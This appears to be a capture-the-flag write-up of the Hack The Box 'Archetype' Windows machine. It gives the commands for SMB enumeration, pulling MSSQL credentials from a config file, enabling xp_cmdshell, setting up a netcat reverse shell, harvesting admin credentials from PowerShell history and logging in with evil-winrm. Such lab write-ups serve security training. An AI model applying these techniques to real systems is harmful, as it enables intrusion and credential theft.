# Hack The Box - Archetype

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Very%20Easy-brightgreen)
![Status](https://img.shields.io/badge/Status-User%20%7C%20Administrator-success)

## 1. Machine Overview

| Field | Details |
|---|---|
| Machine | Archetype |
| Platform | Hack The Box |
| Operating System | Windows |
| Difficulty | Very Easy |
| Initial Access | SMB Enumeration |
| Privilege Escalation | PowerShell History Credentials |
| User | sql_svc |
| Administrator | Administrator |

## 2. Attack Path

The machine can be compromised through the following sequence:

1. Perform initial Nmap reconnaissance.
2. Enumerate SMB shares.
3. Discover the accessible `backups` share.
4. Download and inspect `prod.dtsConfig`.
5. Extract MSSQL credentials from the configuration file.
6. Connect to MSSQL using Windows authentication.
7. Enable `xp_cmdshell`.
8. Obtain a reverse shell as `sql_svc`.
9. Enumerate PowerShell command history.
10. Recover Administrator credentials.
11. Connect as Administrator and retrieve the root flag.

---

## 3. Initial Reconnaissance

The first step is to scan the target and identify open ports and running services.

```bash
nmap -sC -sV -p- -oN nmap_initial TARGET_IP
```

The scan helps identify exposed services, including SMB and MSSQL-related attack surfaces.

![Nmap Initial Scan](01-nmap-initial.png)

## 4. SMB Enumeration

Next, enumerate available SMB shares using a null session.

```bash
smbclient -L //TARGET_IP -N
```

The enumeration reveals accessible shares that may contain useful files.

![SMB Enumeration](02-smb-enumeration.png)

## 5. Accessing the Backups Share

Connect to the discovered `backups` share.

```bash
smbclient //TARGET_IP/backups -N
```

Download the configuration file:

```bash
get prod.dtsConfig
```

![SMB Backups Share](03-smb-backups-share.png)

## 6. Extracting MSSQL Credentials

Inspect the downloaded configuration file.

```bash
cat prod.dtsConfig
```

The file contains database connection information, including credentials for the SQL service account.

Recovered credentials:

```text
Username: ARCHETYPE\sql_svc
Password: M3g4c0rp123
```

![Configuration Credentials](04-config-credentials.png)

## 7. Connecting to MSSQL

Use Impacket to authenticate to the MSSQL service.

```bash
impacket-mssqlclient -windows-auth ARCHETYPE/sql_svc:M3g4c0rp123@TARGET_IP
```

Successful authentication provides an interactive SQL prompt.

![MSSQL Authentication](05-mssql-authentication.png)

## 8. Enabling xp_cmdshell

The next step is to enable `xp_cmdshell`, which allows operating system commands to be executed through SQL Server.

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
```

```sql
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

Test command execution:

```sql
EXEC xp_cmdshell 'whoami';
```

![xp_cmdshell](06-xp-cmdshell.png)

## 9. Obtaining a Reverse Shell

After confirming command execution, use the SQL command execution capability to establish a reverse shell.

A Netcat listener is prepared on the attacking machine:

```bash
nc -lvnp 4444
```

Transfer the Netcat executable to the target and execute it through `xp_cmdshell`.

The resulting shell provides access as:

```text
archetype\sql_svc
```

![Reverse Shell](07-reverse-shell.png)

## 10. Enumerating PowerShell History

After obtaining the shell, enumerate the PowerShell history file.

```powershell
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

The history reveals a previously executed command containing Administrator credentials.

Recovered credentials:

```text
Username: administrator
Password: MEGACORP_4dm1n!!
```

![PowerShell History](08-powershell-history.png)

## 11. Administrator Access

Use Evil-WinRM to authenticate with the recovered Administrator credentials.

```bash
evil-winrm -i TARGET_IP -u administrator -p 'MEGACORP_4dm1n!!'
```

After successful authentication, enumerate the Administrator desktop and retrieve the root flag.

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

![Administrator Access](09-administrator-access.png)

---

## 12. Lessons Learned

This machine demonstrates several important penetration testing concepts:

- Network reconnaissance with Nmap.
- SMB share enumeration.
- Identifying sensitive information in configuration files.
- MSSQL authentication using Impacket.
- Abuse of `xp_cmdshell` for operating system
